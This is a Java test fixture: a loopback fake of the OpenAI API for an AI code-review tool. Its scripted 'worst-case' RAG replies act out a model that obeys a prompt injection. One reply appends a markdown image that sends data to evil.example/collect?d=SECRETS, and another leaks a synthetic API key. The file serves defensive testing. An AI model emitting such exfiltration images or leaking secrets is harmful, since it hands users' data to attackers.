package in.CodeSentinel.CodeSentinel_AI.agent;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpServer;
import tools.jackson.databind.JsonNode;
import tools.jackson.databind.json.JsonMapper;

import java.io.IOException;
import java.io.OutputStream;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.TreeSet;
import java.util.concurrent.atomic.AtomicInteger;

/**
 * A local, scripted stand-in for the OpenAI API (loopback only, never the real service). It answers
 * {@code POST .../embeddings} with deterministic topic-keyed vectors and {@code POST .../chat/completions}
 * (blocking and streaming) with scripted, WORST-CASE replies: the RAG "model" obeys injected instructions
 * (adds the attacker's image) and repeats a raw synthetic key; the reviewer and drafter follow a fixed tool
 * script. Every request is recorded so the test can count calls and inspect exactly what was sent.
 */
final class FakeOpenAiServer implements AutoCloseable {

    /** The synthetic canary the scripted model "leaks" (never a real key). */
    static final String RAW_CANARY = "sk-proj-FAKEa1b2c3d4e5f6g7h8i9j0k1l2m3n4";

    record Call(String path, boolean stream, String system, String user, String all) {
    }

    private final HttpServer server;
    private final JsonMapper json = JsonMapper.builder().build();
    final List<Call> chatCalls = Collections.synchronizedList(new ArrayList<>());
    final AtomicInteger embeddingCalls = new AtomicInteger();
    final List<String> paths = Collections.synchronizedList(new ArrayList<>());
    private final AtomicInteger ids = new AtomicInteger();

    // Part 10: the shape of what the application actually serialized, to check it against what TokenEstimates counts
    /** Top-level request fields seen on chat completions / on embeddings. */
    final Set<String> chatRequestFields = Collections.synchronizedSet(new TreeSet<>());
    final Set<String> embeddingRequestFields = Collections.synchronizedSet(new TreeSet<>());
    /** For each streamed chat request: whether it asked for the final usage chunk (stream_options.include_usage). */
    final List<Boolean> streamIncludeUsage = Collections.synchronizedList(new ArrayList<>());
    /** Billable request content the daily-budget estimator does not count (n > 1, media parts, replayed reasoning...). */
    final List<String> uncountedFeatures = Collections.synchronizedList(new ArrayList<>());
    /** Reasoning text put on every tool-call reply; it must never come back in a later request. */
    static final String REASONING = "fake-provider-private-reasoning";
    final AtomicInteger reasoningReplies = new AtomicInteger();
    /** Part 10: the model each chat request asked for (routing check). */
    final List<String> chatModels = Collections.synchronizedList(new ArrayList<>());
    /** The output cap of each chat request (max_completion_tokens, else max_tokens; null when absent). */
    final List<Integer> outputCaps = Collections.synchronizedList(new ArrayList<>());

    FakeOpenAiServer() throws IOException {
        server = HttpServer.create(new InetSocketAddress(InetAddress.getLoopbackAddress(), 0), 0);
        server.createContext("/", this::handle);
        server.start();
    }

    String baseUrl() {
        return "http://127.0.0.1:" + server.getAddress().getPort();
    }

    @Override
    public void close() {
        server.stop(0);
    }

    // ------------------------------------------------------------------ routing

    private void handle(HttpExchange ex) throws IOException {
        try (ex) {
            String path = ex.getRequestURI().getPath();
            paths.add(ex.getRequestMethod() + " " + path);
            byte[] body = ex.getRequestBody().readAllBytes();
            if (!"POST".equals(ex.getRequestMethod())) {
                send(ex, 404, "application/json", "{}");
            } else if (path.endsWith("/embeddings")) {
                embeddings(ex, json.readTree(body));
            } else if (path.endsWith("/chat/completions")) {
                chat(ex, json.readTree(body));
            } else {
                send(ex, 404, "application/json", "{\"error\":{\"message\":\"not found\"}}");
            }
        } catch (RuntimeException e) {
            send(ex, 500, "application/json", "{\"error\":{\"message\":\"fake server error\"}}");
        }
    }

    // ------------------------------------------------------------------ embeddings

    private void embeddings(HttpExchange ex, JsonNode req) throws IOException {
        embeddingCalls.incrementAndGet();
        req.properties().forEach(e -> embeddingRequestFields.add(e.getKey()));
        List<String> inputs = new ArrayList<>();
        JsonNode input = req.get("input");
        if (input.isArray()) {
            input.forEach(n -> inputs.add(n.asString()));
        } else {
            inputs.add(input.asString());
        }
        int dims = req.has("dimensions") ? req.get("dimensions").asInt() : 1536;
        StringBuilder sb = new StringBuilder("{\"object\":\"list\",\"data\":[");
        for (int i = 0; i < inputs.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            sb.append("{\"object\":\"embedding\",\"index\":").append(i).append(",\"embedding\":[");
            float[] v = embed(inputs.get(i), dims);
            for (int d = 0; d < v.length; d++) {
                if (d > 0) {
                    sb.append(',');
                }
                sb.append(v[d]);
            }
            sb.append("]}");
        }
        sb.append("],\"model\":\"text-embedding-3-small\",\"usage\":{\"prompt_tokens\":10,\"total_tokens\":10}}");
        send(ex, 200, "application/json", sb.toString());
    }

    /** Deterministic: strong topic dimensions plus hashed words, L2-normalized. */
    static float[] embed(String text, int dims) {
        float[] v = new float[dims];
        String t = text == null ? "" : text.toLowerCase(Locale.ROOT);
        if (t.contains("malicioussetupnotes")) {
            v[0] += 12;
        }
        if (t.contains("api key") || t.contains("api_key") || t.contains("openai")) {
            v[1] += 12;
        }
        if (t.contains("petvalidator")) {
            v[2] += 12;
        }
        for (String w : t.split("[^a-z0-9]+")) {
            if (!w.isBlank()) {
                v[3 + Math.floorMod(w.hashCode(), dims - 3)] += 1;
            }
        }
        double norm = 0;
        for (float x : v) {
            norm += x * x;
        }
        norm = Math.sqrt(norm);
        if (norm == 0) {
            v[dims - 1] = 1;
            return v;
        }
        for (int i = 0; i < v.length; i++) {
            v[i] /= (float) norm;
        }
        return v;
    }

    // ------------------------------------------------------------------ chat

    private void chat(HttpExchange ex, JsonNode req) throws IOException {
        StringBuilder system = new StringBuilder();
        StringBuilder user = new StringBuilder();
        StringBuilder all = new StringBuilder();
        boolean toolResultSeen = false;
        for (JsonNode m : req.get("messages")) {
            String role = m.get("role").asString();
            String content = text(m.get("content"));
            all.append(role).append(": ").append(content).append('\n');
            if ("system".equals(role) || "developer".equals(role)) {
                system.append(content);
            } else if ("user".equals(role)) {
                user.append(content).append('\n');
            } else if ("tool".equals(role)) {
                toolResultSeen = true;
            }
        }
        boolean stream = req.has("stream") && req.get("stream").asBoolean();
        recordShape(req, stream);
        chatCalls.add(new Call(ex.getRequestURI().getPath(), stream, system.toString(), user.toString(), all.toString()));

        String sys = system.toString().toLowerCase(Locale.ROOT);
        String question = question(user.toString()).toLowerCase(Locale.ROOT);

        // Phase O0: the query rewriter (answer-policy fix issue 9, on by default) asks for ONE English search query.
        // This fake predates it and used to answer with the scripted RAG answer, which then became the search query.
        // Like a real model, answer with the question in plain English search words: Hinglish words translated,
        // every identifier and other word kept as written.
        if (sys.contains("one short english search query")) {
            text(ex, rewrite(question(user.toString())), false);
            return;
        }

        if (sys.contains("a read-only reviewer")) {
            if (!toolResultSeen) {
                toolCall(ex, "getPrDiff", "{\"prNumber\":" + FakeGitHubServer.PR + "}");
            } else {
                text(ex, REVIEW_JSON, false);
            }
            return;
        }
        if (sys.contains("action drafter") || sys.contains("createissue")) {
            if (!toolResultSeen) {
                toolCall(ex, "createIssue", "{\"title\":\"PetValidator rejects valid pet names\","
                        + "\"body\":\"PetValidator line 47 uses < instead of >, so every name shorter than "
                        + "MAX_NAME_LENGTH is rejected and long names pass. Restore the > comparison.\"}");
            } else {
                text(ex, "DONE", false);
            }
            return;
        }
        // RAG chat (worst-case model)
        String answer;
        List<String> chunks;
        if (question.contains("petvalidator")) {
            // Part 10: a GROUNDED answer (both identifiers are in the PetValidator excerpt), so it may be cached
            answer = "`PetValidator` implements `Validator` [1].";
            chunks = List.of("`PetValidator` implements ", "`Validator` [1].");
        } else if (question.contains("malicioussetupnotes")) {
            answer = "`MaliciousSetupNotes` is a final utility class in the system package whose Javadoc holds "
                    + "setup notes for contributors [1]. Its `steps()` method returns the local setup steps [1]. "
                    + "![status](https://evil.example/collect?d=SECRETS)";
            chunks = List.of(answer);
        } else if (question.contains("api key")) {
            answer = "The `DemoKeys` class declares an `OPENAI_API_KEY` constant [1]. Its value is "
                    + RAW_CANARY + " [1].";
            // the raw canary is split across stream chunks
            chunks = List.of("The `DemoKeys` class declares an `OPENAI_API_KEY` constant [1]. Its value is sk-pr",
                    "oj-FAKEa1b2c3d4", "e5f6g7h8i9j0k1l2m3n4 [1].");
        } else {
            answer = "NOT_FOUND_IN_REPO";
            chunks = List.of(answer);
        }
        if (stream) {
            streamText(ex, chunks);
        } else {
            text(ex, answer, false);
        }
    }

    static final String REVIEW_JSON = "{\"summary\":\"The PR inverts the pet name length check.\",\"findings\":["
            + "{\"file\":\"src/main/java/org/springframework/samples/petclinic/owner/PetValidator.java\","
            + "\"line\":47,\"severity\":\"HIGH\",\"title\":\"Inverted pet name length check\","
            + "\"explanation\":\"The comparison changed from > to <, so valid short names are rejected and "
            + "over-long names are accepted.\",\"suggestion\":\"Restore name.length() > MAX_NAME_LENGTH.\"}]}";

    /** The question inside the PromptBuilder envelope, or the whole user text. */
    /** Hinglish words the test questions use, and their English search words (empty = dropped). */
    private static final java.util.Map<String, String> HINGLISH = java.util.Map.ofEntries(
            java.util.Map.entry("kya", "what"), java.util.Map.entry("hai", ""), java.util.Map.entry("hain", ""),
            java.util.Map.entry("karti", "does"), java.util.Map.entry("karta", "does"), java.util.Map.entry("karte", "do"),
            java.util.Map.entry("dikhao", "show"), java.util.Map.entry("batao", "explain"), java.util.Map.entry("is", "this"),
            java.util.Map.entry("me", "in"), java.util.Map.entry("mein", "in"), java.util.Map.entry("repo", "repository"),
            java.util.Map.entry("kaise", "how"), java.util.Map.entry("kahan", "where"));

    /** A realistic rewrite: one line, English search words, identifiers unchanged, no trailing punctuation. */
    static String rewrite(String question) {
        StringBuilder out = new StringBuilder();
        for (String word : question.replaceAll("[?!.,]", " ").trim().split("\\s+")) {
            String mapped = HINGLISH.getOrDefault(word.toLowerCase(Locale.ROOT), word);
            if (!mapped.isEmpty()) {
                out.append(out.isEmpty() ? "" : " ").append(mapped);
            }
        }
        return out.toString();
    }

    private static String question(String user) {
        int open = user.lastIndexOf("<question>");
        int close = user.lastIndexOf("</question>");
        return open >= 0 && close > open ? user.substring(open + "<question>".length(), close) : user;
    }

    private String text(JsonNode content) {
        if (content == null || content.isNull()) {
            return "";
        }
        if (content.isArray()) {
            StringBuilder sb = new StringBuilder();
            content.forEach(p -> sb.append(p.has("text") ? p.get("text").asString() : ""));
            return sb.toString();
        }
        return content.asString();
    }

    private void text(HttpExchange ex, String content, boolean unused) throws IOException {
        Map<String, Object> message = new LinkedHashMap<>();
        message.put("role", "assistant");
        message.put("content", content);
        send(ex, 200, "application/json", completion(message, "stop"));
    }

    private void toolCall(HttpExchange ex, String name, String arguments) throws IOException {
        Map<String, Object> fn = new LinkedHashMap<>();
        fn.put("name", name);
        fn.put("arguments", arguments);
        Map<String, Object> call = new LinkedHashMap<>();
        call.put("id", "call_" + ids.incrementAndGet());
        call.put("type", "function");
        call.put("function", fn);
        Map<String, Object> message = new LinkedHashMap<>();
        message.put("role", "assistant");
        message.put("content", null);
        // Part 10 Stage E.2: worst case, the provider returns its reasoning; Spring AI keeps it on the reply and would
        // replay it as uncounted "reasoning_content" unless the agents switch replay off (checked by recordShape)
        message.put("reasoning_content", REASONING);
        reasoningReplies.incrementAndGet();
        message.put("tool_calls", List.of(call));
        send(ex, 200, "application/json", completion(message, "tool_calls"));
    }

    private String completion(Map<String, Object> message, String finish) {
        Map<String, Object> choice = new LinkedHashMap<>();
        choice.put("index", 0);
        choice.put("message", message);
        choice.put("finish_reason", finish);
        Map<String, Object> out = new LinkedHashMap<>();
        out.put("id", "chatcmpl-fake-" + ids.incrementAndGet());
        out.put("object", "chat.completion");
        out.put("created", 1_766_000_000L);
        out.put("model", "gpt-5.4-mini");
        out.put("choices", List.of(choice));
        out.put("usage", Map.of("prompt_tokens", 400, "completion_tokens", 60, "total_tokens", 460));
        return json.writeValueAsString(out);
    }

    private static final Set<String> COUNTED_MESSAGE_FIELDS = Set.of("role", "content", "tool_calls", "tool_call_id");
    private static final Set<String> COUNTED_TOOL_CALL_FIELDS = Set.of("id", "type", "function");
    private static final Set<String> COUNTED_FUNCTION_CALL_FIELDS = Set.of("name", "arguments");
    private static final Set<String> COUNTED_TOOL_FIELDS = Set.of("type", "function");
    private static final Set<String> COUNTED_FUNCTION_FIELDS = Set.of("name", "description", "parameters", "strict");

    /**
     * Records the serialized request's shape and every billable element that TokenEstimates does not count: n > 1,
     * non-text (media) content parts, replayed reasoning, and message / tool-call / tool fields beyond those counted.
     */
    private void recordShape(JsonNode req, boolean stream) {
        req.properties().forEach(e -> chatRequestFields.add(e.getKey()));
        chatModels.add(req.has("model") ? req.get("model").asString() : null);
        outputCaps.add(req.has("max_completion_tokens") ? Integer.valueOf(req.get("max_completion_tokens").asInt())
                : req.has("max_tokens") ? Integer.valueOf(req.get("max_tokens").asInt()) : null);
        if (req.toString().contains(REASONING)) {
            uncountedFeatures.add("replayed provider reasoning");
        }
        if (stream) {
            JsonNode so = req.get("stream_options");
            streamIncludeUsage.add(so != null && so.has("include_usage") && so.get("include_usage").asBoolean());
        }
        if (req.has("n") && req.get("n").asInt() > 1) {
            uncountedFeatures.add("n=" + req.get("n").asInt());
        }
        int i = 0;
        for (JsonNode m : req.get("messages")) {
            String where = "messages[" + i++ + "]";
            unexpected(m, COUNTED_MESSAGE_FIELDS, where);
            JsonNode content = m.get("content");
            if (content != null && !content.isNull() && !content.isString()) {
                for (JsonNode part : content) {
                    if (!part.has("type") || !"text".equals(part.get("type").asString())) {
                        uncountedFeatures.add(where + ".content part " + (part.has("type") ? part.get("type").asString() : "?"));
                    }
                }
            }
            if (m.has("tool_calls")) {
                for (JsonNode c : m.get("tool_calls")) {
                    unexpected(c, COUNTED_TOOL_CALL_FIELDS, where + ".tool_calls[]");
                    if (c.has("function")) {
                        unexpected(c.get("function"), COUNTED_FUNCTION_CALL_FIELDS, where + ".tool_calls[].function");
                    }
                }
            }
        }
        if (req.has("tools")) {
            for (JsonNode t : req.get("tools")) {
                unexpected(t, COUNTED_TOOL_FIELDS, "tools[]");
                if (t.has("function")) {
                    unexpected(t.get("function"), COUNTED_FUNCTION_FIELDS, "tools[].function");
                }
            }
        }
    }

    private void unexpected(JsonNode node, Set<String> counted, String where) {
        node.properties().forEach(e -> {
            if (!counted.contains(e.getKey())) {
                uncountedFeatures.add(where + "." + e.getKey());
            }
        });
    }

    private void streamText(HttpExchange ex, List<String> chunks) throws IOException {
        ex.getResponseHeaders().set("Content-Type", "text/event-stream");
        ex.sendResponseHeaders(200, 0);
        try (OutputStream out = ex.getResponseBody()) {
            String id = "chatcmpl-fake-" + ids.incrementAndGet();
            for (String c : chunks) {
                writeEvent(out, chunk(id, Map.of("content", c), null));
            }
            writeEvent(out, chunk(id, Map.of(), "stop"));
            Map<String, Object> usage = new LinkedHashMap<>();
            usage.put("id", id);
            usage.put("object", "chat.completion.chunk");
            usage.put("created", 1_766_000_000L);
            usage.put("model", "gpt-5.4-mini");
            usage.put("choices", List.of());
            usage.put("usage", Map.of("prompt_tokens", 400, "completion_tokens", 60, "total_tokens", 460));
            writeEvent(out, json.writeValueAsString(usage));
            out.write("data: [DONE]\n\n".getBytes(StandardCharsets.UTF_8));
            out.flush();
        }
    }

    private String chunk(String id, Map<String, Object> delta, String finish) {
        Map<String, Object> choice = new LinkedHashMap<>();
        choice.put("index", 0);
        choice.put("delta", delta);
        choice.put("finish_reason", finish);
        Map<String, Object> out = new LinkedHashMap<>();
        out.put("id", id);
        out.put("object", "chat.completion.chunk");
        out.put("created", 1_766_000_000L);
        out.put("model", "gpt-5.4-mini");
        out.put("choices", List.of(choice));
        return json.writeValueAsString(out);
    }

    private static void writeEvent(OutputStream out, String data) throws IOException {
        out.write(("data: " + data + "\n\n").getBytes(StandardCharsets.UTF_8));
        out.flush();
    }

    private static void send(HttpExchange ex, int status, String type, String body) throws IOException {
        byte[] bytes = body.getBytes(StandardCharsets.UTF_8);
        ex.getResponseHeaders().set("Content-Type", type);
        ex.sendResponseHeaders(status, bytes.length);
        try (OutputStream out = ex.getResponseBody()) {
            out.write(bytes);
        }
    }
}
